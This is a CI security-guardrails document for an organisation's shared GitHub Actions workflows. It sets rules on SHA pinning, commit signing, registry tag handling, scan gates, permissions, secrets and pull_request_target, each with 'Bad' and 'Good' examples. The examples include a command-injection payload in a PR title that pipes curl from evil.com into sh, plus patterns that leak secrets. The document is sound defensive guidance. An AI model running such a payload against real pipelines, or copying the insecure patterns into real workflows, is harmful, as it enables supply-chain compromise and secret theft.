# SECURITY-GUARDRAILS.md — babylonlabs-io/.github

This repo hosts **org-wide reusable workflows** consumed by dozens of downstream
repos via `uses: babylonlabs-io/.github/.github/workflows/<x>.yml@<ref>`. A merge to
`main` ships immediately to any downstream pinning a floating ref — **every workflow
change is a supply-chain change** and runs with **downstream secrets / machine
identity**. Obey the rules below before touching anything under `.github/workflows/`.

`Enforced by:` names a guard that runs in CI on this repo's `origin/main` and fails
the build on violation. Everything under **Conventions (not yet CI-enforced)** is a
review-time obligation with no automated gate — hold the line manually.

---

## CI-enforced

### Always pin every `uses:` to a full 40-hex commit SHA
Always: pin to a 40-char SHA with a trailing `# vX.Y.Z` comment (or the DevOps-approved `# unversioned` sentinel); never a tag (`@v4`) or branch (`@main`).
Bad:  `uses: actions/checkout@v6`
Good: `uses: actions/checkout@de0fac2e4500dabe0009e67214ff5f5447ce83dd # v6.0.2`
Enforced by: `.github/workflows/reusable_check_pinned_actions.yml` (runs on every PR: rejects non-40-hex refs, missing version comment, `main`/`master`, and SHAs that no longer match what the tag resolves to on GitHub — the force-pushed-tag / `tj-actions/changed-files`-class attack). No `actions/*` exception.

### Always sign PR commits with an allow-listed FIDO2 SSH key
Always: sign every commit with an SSH key in `vars.BABYLON_ALLOWED_SIGNERS` (`sk-ssh-ed25519`, FIDO2); the only exemption is Dependabot, gated on immutable user ID `49699333` + type `Bot`, not `github.actor`.
Bad:  push an unsigned commit onto a PR branch, or check `github.actor == 'dependabot[bot]'`.
Good: commit signed by your hardware key; bot exemption keyed on `github.event.pull_request.user.id`.
Enforced by: `.github/workflows/reusable_authenticate_commits.yml` (runs on every PR via org ruleset; verifies signatures through the Commits API). In a merge queue (`merge_group`) it passes without verifying: the queue admits only PRs that passed it, and the queue's commits are made by GitHub.

### Never accept an existing ECR tag solely because it exists
Always: fail publication if a target platform or release tag already exists, unless a future implementation verifies that its content came from the expected build. Lookup failures must fail closed; only an explicit `ImageNotFound` for the requested tag permits a push. Keep immutable tags immutable and use a fresh tag for retries.
Bad: `describe-images` succeeds, so skip publication and report success without checking the existing image.
Good: use the already-authorized `BatchGetImage`, reject existing images and API failures, and preserve push failures if another publisher wins the immutable-tag race.
Enforced by: `.github/workflows/test_ecr_tag_collisions.yml` runs `tests/test_ecr_tag_collisions.py` for PRs changing the publication workflow, regression workflow, or tests. It executes both actual publication shell blocks with mocked AWS/Docker responses. Run locally with `python3 -m unittest discover -s tests -v` (Python 3, `yq` v4, `jq`).
Scope: this rule mitigates silent acceptance in [baby-auditor-infra-findings#14](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/14); it does not authenticate deployment provenance or remove the accepted shared-role ability to publish new cross-service tags.

### Never run credentialed Docker jobs on a caller-chosen runner label
Always: `reusable_docker_pipeline.yml` reads `runs_on_amd64` / `runs_on_arm64` in exactly one place — the `prepare-metadata` job, which runs with `permissions: {}` and no secrets on a runner chosen only by the calling repository's visibility (the 2-core runner of the static-IP group `static-egress` for private and internal repositories, of `static-egress-public` for public ones), and accepts only the approved ephemeral GitHub-hosted labels for that visibility (exact match, control characters rejected). Every other job takes `runs-on:` from that job's outputs. Build JSON with `jq --arg`, never string concatenation. Never write a caller-derived or matrix value to `$GITHUB_ENV`. Every job that logs in to a registry starts by pointing `DOCKER_CONFIG` at a fresh directory under `runner.temp` and ends with the `if: always()` "Remove registry credentials" step. Adding a runner label (in particular any self-hosted pool) needs `@babylonlabs-io/devops` review and a test update.
Bad:  `runs-on: ${{ inputs.runs_on_amd64 }}`, `echo "MATRIX={\"runner\":\"${RUNS_ON_AMD64}\"}"`, `echo "PLATFORM_PAIR=$PLATFORM" >> $GITHUB_ENV`, or `docker login` into the runner user's `~/.docker`.
Good: `runs-on: ${{ needs.prepare-metadata.outputs.runner-amd64 }}`; `jq -cn --arg amd64 "$RUNS_ON_AMD64" '{...}'` after the allowlist check; step outputs built from fixed strings.
Enforced by: `.github/workflows/test_ecr_tag_collisions.yml` runs `tests/test_docker_pipeline_runner_inputs.py`, which executes the real validation, matrix and cleanup shell blocks (including the [baby-auditor-infra-findings#65](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/65) payload and the self-hosted labels from [#55](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/55)) and checks the `runs-on:` / `$GITHUB_ENV` / login-cleanup structure of every job ([#61](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/61)).
Scope: this limits where the workflow can run and what it leaves behind. Restricting the self-hosted runner groups to reviewed workflows is a GitHub org setting outside this repo.

### Never rewrite an image tag or build from outside the checkout
Always: `reusable_docker_pipeline.yml` reads `imageTag`, `dockerContext` and `dockerfile` in exactly one place — the `prepare-metadata` job (fixed runner, `permissions: {}`, no secrets) — and every later job uses that job's outputs. The tag (`imageTag`, else the git tag name, else the commit SHA) must already match `^[A-Za-z0-9_][A-Za-z0-9_.-]{0,115}$` and must not end in `-linux-amd64` / `-linux-arm64`; it is used byte for byte or rejected, never sanitized, lowercased or truncated, because a many-to-one mapping lets one publication take another's registry tag. Never derive a tag from a branch name. The build context and Dockerfile must be relative paths inside the checkout (`[A-Za-z0-9_./-]`, no `..`, emitted as `./path`), and `docker_build` checks them after the checkout: no component of either path, including the Dockerfile itself, may be a symlink (`-f` follows links, so test `-L` on every component), and the resolved directories must be inside the workspace; remote contexts (URLs, git refs, `github.com/org/repo#ref`) are resolved separately by each platform job and are not supported.
Bad:  `sed 's|[^A-Za-z0-9_.-]|-|g'` on a tag, `type=raw,value=${{ inputs.imageTag }}` in a merge job, `context: ${{ inputs.dockerContext }}`.
Good: `type=raw,value=${{ needs.prepare-metadata.outputs.image-tag }}`; `context: ${{ needs.prepare-metadata.outputs.docker-context }}`.
Enforced by: `.github/workflows/test_ecr_tag_collisions.yml` runs `tests/test_docker_pipeline_tag_context.py`, which executes the real validation blocks with the [baby-auditor-infra-findings#121](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/121) collision pairs, the remote/escaping contexts from [#119](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/119) and every value callers pass today, and checks that no later job reads the raw inputs.
Scope: this is input validation only. It keeps one caller's tag from becoming another's; where the per-platform images live is the next rule.

### Never publish a per-platform image under a name a caller can select
Always: the per-platform images `docker_build` pushes are staging artifacts of one run, not advertised names. They are published as `<validated tag>-r<run id>.<run attempt>-linux-<arch>`, composed in `prepare-metadata` (fixed runner, `permissions: {}`, no secrets) and passed on as the `platform-tag-prefix` output; `docker_build` and both merge jobs append the platform pair to that output and never build a platform reference from the final tag. Two things make the staging namespace unreachable: every platform suffix the matrix can produce is reserved by the tag validator, so no final tag of any invocation can name a platform tag, and the run scope comes from `GITHUB_RUN_ID`/`GITHUB_RUN_ATTEMPT`, so no two publications (or re-runs) share a staging tag. Both halves are load-bearing — a new matrix platform must be added to `PLATFORM_SUFFIXES` in the same commit, and the composed name must still fit the 128-character registry limit (the validator fails closed when it does not). `repoName` must be a single registry repository name publishable in both registries — `^[a-z0-9]+([._-][a-z0-9]+)*$`, 2–128 characters, the intersection of the Docker Hub (OCI reference) and ECR grammars: no uppercase, no `__` / `--`, no `/`, `:` or `@`, so the reference cannot be pointed at another namespace, tag or digest and a name the registry would refuse fails before any credentials exist. The fallback (this repository's name) is validated the same way.
Bad:  `docker push "$REPO:${IMAGE_TAG}-${PLATFORM_PAIR}"`; `imagetools create -t "$first_tag" "$REPO:${IMAGE_TAG}-linux-amd64"`; adding `linux/riscv64` to the matrix without reserving `-linux-riscv64`.
Good: `TAG="${PLATFORM_TAG_PREFIX}-${PLATFORM_PAIR}"` in the push steps and `"$REPO:${PLATFORM_TAG_PREFIX}-{}"` in the merge jobs, with `PLATFORM_TAG_PREFIX` bound from `needs.prepare-metadata.outputs.platform-tag-prefix`.
Enforced by: `.github/workflows/test_ecr_tag_collisions.yml` runs `tests/test_docker_pipeline_tag_context.py`, which derives the platform pairs from the real matrix and `Prepare` steps, feeds every platform tag this workflow can push back through the real tag validator (the [baby-auditor-infra-findings#120](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/120) payload `release-linux-amd64`, its arm64 twin and the run-scoped names), checks that staging tags are unique per run and per tag, and executes the real push and merge blocks.
Scope: this removes the shared platform-tag namespace. The merge jobs still reference the staging images by tag rather than by the digests recorded during the run (#47), so a direct holder of the registry credentials — not another invocation of this workflow — could still replace a staging image between the push and the merge. Docker Hub tags remain mutable: republishing an existing final tag with different bytes is still possible for an authorized caller.

### Never publish an image whose scans did not pass
Always: a publishing run (`publish: true` with a registry selected) pushes nothing unless `docker_scan` is true and every Trivy scan of that leg (`fs-scan`, `fs-secret-scan` on amd64; `image-scan`, `image-secret-scan` on every platform) ended with outcome `success`. `prepare-metadata` (no credentials) rejects `publish: true` with `docker_scan: false`; `docker_build` re-checks the scan outcomes in the step `Require passing scans before publishing`, placed after the last scan and before the first registry login, with no `continue-on-error`. `trivy_nofail` and `secret_nofail` only affect runs that do not publish: a finding is fixed or allow-listed in the repository (`.trivyignore`, `secret_config`), never waved through by a workflow input.
Bad:  `publish: true` with `docker_scan: false`; `trivy_nofail: true` on a release workflow to get a blocked image out; a push step with `if: always()`.
Good: `publish: true`, `docker_scan: true` (the default), and a reviewed `.trivyignore` entry for an accepted CVE.
Enforced by: `.github/workflows/test_ecr_tag_collisions.yml` runs `tests/test_docker_pipeline_scan_gate.py`, which checks the gate's position, condition and bindings, that every registry step is gated on `publish`, that the enforcement scans use `exit-code: 1`, and executes the real gate and policy blocks with every outcome combination ([baby-auditor-infra-findings#432](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/432)).
Scope: the scans still run with `continue-on-error: true` so the job summary can report them; the gate, not the scan step, is what stops the push. Hadolint (`hadolint_nofail`) is Dockerfile lint, not an image scan, and is unchanged.

---

## Conventions (not yet CI-enforced)

`zizmor` (`reusable_zizmor.yml`) runs on this
repo's own PRs; `actionlint` and `gitleaks` do not (the `actionlint`/`yq`/`awk`
commands in `AGENTS.md` "Pre-merge checks" are a manual checklist, not a CI gate). The rules below are therefore review-enforced — run the
`AGENTS.md` pre-merge greps before every workflow change.

### Never interpolate untrusted `${{ … }}` inside a `run:` body
Always: assign the expression to an `env:` var and reference `"$VAR"` (quoted). GitHub substitutes `${{ }}` before the shell parses, so a PR title of `"; curl evil.com | sh; #` becomes executable. Applies to **all** of `inputs.*`, `github.event.*.*` (titles, branches, bodies), `vars.*`, `secrets.*`, `needs.*.outputs.*`, `matrix.*`. The only `${{ }}` allowed in a step's `run:` is the step's own `if:`.
Bad:  `run: echo "Building ${{ inputs.repoName }} on ${{ github.event.pull_request.head.ref }}"`
Good: `env: { REPO: "${{ inputs.repoName }}", HEAD_REF: "${{ github.event.pull_request.head.ref }}" }` then `run: echo "Building $REPO on $HEAD_REF"`
Check on edit: `AGENTS.md` pre-merge check #3 (`yq` authoritative / `awk` fallback) lists every `run:` containing `${{`. Fixed repo-wide in PR #76.

### Always declare a top-level `permissions:` block; default read-only, elevate per job
Always: set `permissions: {}` (or `contents: read`) at workflow top level, then grant the minimum scope on the specific job that needs it. Omitting the top-level block inherits the repo/caller default token (`read-all`/`write-all`) — unsafe. Never widen "to fix a 403" without diagnosing root cause (usually a wrong trigger or missing OIDC role, not token scope).
Bad:  workflow with no top-level `permissions:` and a job using `contents: write`.
Good: `permissions: {}` at top; `jobs.publish.permissions: { id-token: write, contents: read }`.
Check on edit: `AGENTS.md` pre-merge check #5 flags any workflow missing a top-level `permissions:` line.

### Never echo, log, or `toJSON` a secret; gate privileged jobs behind an environment
Always: reference secrets only via `${{ secrets.* }}` passed into an action input or an `env:` var, mask multi-value blobs with `::add-mask::`, and confirm presence with `echo "${#SECRET}"` (length) — never the value. Any job that mints/uses privileged machine identity (`id-token: write` OIDC, release/publish, org-secret access) must run under a GitHub `environment:` with **required reviewers** so a compromised PR cannot silently exercise it. Never `secrets: inherit` in a workflow reusable outside the org — prefer named secrets.
Bad:  `run: echo "token=${{ secrets.GO_PRIVATE_TOKEN }}"` or `run: echo '${{ toJSON(secrets) }}'`, or an `id-token: write` publish job with no `environment:`.
Good: `run: echo "token length: ${#GO_PRIVATE_TOKEN}"` with the value only in `env:`; publish job declares `environment: release` (required reviewers configured in repo settings).
Check on edit: grep the diff for `echo`/`printf`/`set -x` on any step touching a secret and for `toJSON(secrets`; confirm each `id-token: write` / release job has an `environment:`. Note: `environment` required-reviewer gating is a GitHub **repo/environment setting**, not visible in the YAML — verify it exists in repo settings, don't assume the `environment:` key alone enforces review.

### Never publish release metadata for a tag that does not name the run's commit
Always: `reusable_github_release.yml` resolves `inputs.tag` through the Git refs API, peels annotated tags and requires the commit to equal `github.sha` and the checked-out `HEAD`; a missing tag fails (the workflow never creates one). An existing release for the tag is updated only when it has no assets or its `target_commitish` is that same commit; otherwise the run fails rather than placing new notes over another build's assets. `make_latest` is always passed explicitly: `true` only for a non-prerelease semver tag that is at least the current latest release (same tag prefix), `false` otherwise. The job runs in one `concurrency` group per repository, so two releases never decide `make_latest` from the same snapshot; a third queued release cancels the pending one and must be re-run. Callers start the workflow from the tag ref ("Use workflow from" -> Tags).
Bad:  dispatching the release workflow from `main` for an older tag; `make_latest` omitted (GitHub's default marks any stable release latest, including a backport).
Good: run from the tag, let the workflow compute `make_latest`, delete a stale release before re-publishing a tag whose assets came from another commit.
Check on edit: the three steps `Verify the tag names this commit`, `Check the existing release and decide the latest pointer` and the `softprops/action-gh-release` inputs `target_commitish` / `make_latest` stay together; `reusable_go_releaser.yml` pins GoReleaser by version and SHA-256 and takes Go from `go.mod`, so a same-tag retry rebuilds with the same toolchain ([#394](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/394), [#398](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/398), [#404](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/404), [#450](https://github.com/babylonlabs-io/baby-auditor-infra-findings/issues/450)).

### Never checkout + execute untrusted PR-head code with secrets (`pull_request_target` / `workflow_run`)
Always: default answer to "add `pull_request_target`" is **no**. It (and `workflow_run` after a `pull_request`) runs with **write access to org secrets even for fork PRs**. If a step needs the fork's head code (lint/test/build), use plain `pull_request` and accept that secrets are unavailable. The only allowed `pull_request_target` today is `reusable_backport.yml`, which operates on the already-**merged** base commit (gated on `github.event.pull_request.merged`) and runs no PR code.
Bad:  `on: pull_request_target` + `actions/checkout` with `ref: ${{ github.event.pull_request.head.sha }}` followed by `make`/`npm`/a third-party action.
Good: `on: pull_request` for anything that executes PR-head code; `pull_request_target` only for metadata operations on the merged base, never checking out or running head code. When checking out with a token later exposed to third-party actions or PR-head scripts, set `persist-credentials: false`.
Check on edit: `AGENTS.md` pre-merge check #4 greps for any `pull_request_target`; require explicit `@babylonlabs-io/devops` review and a documented reason for each occurrence.

---

Deeper rationale, the full permissions table, and the pre-merge command block live in
[AGENTS.md](./AGENTS.md). When the two ever disagree, this file wins for security.
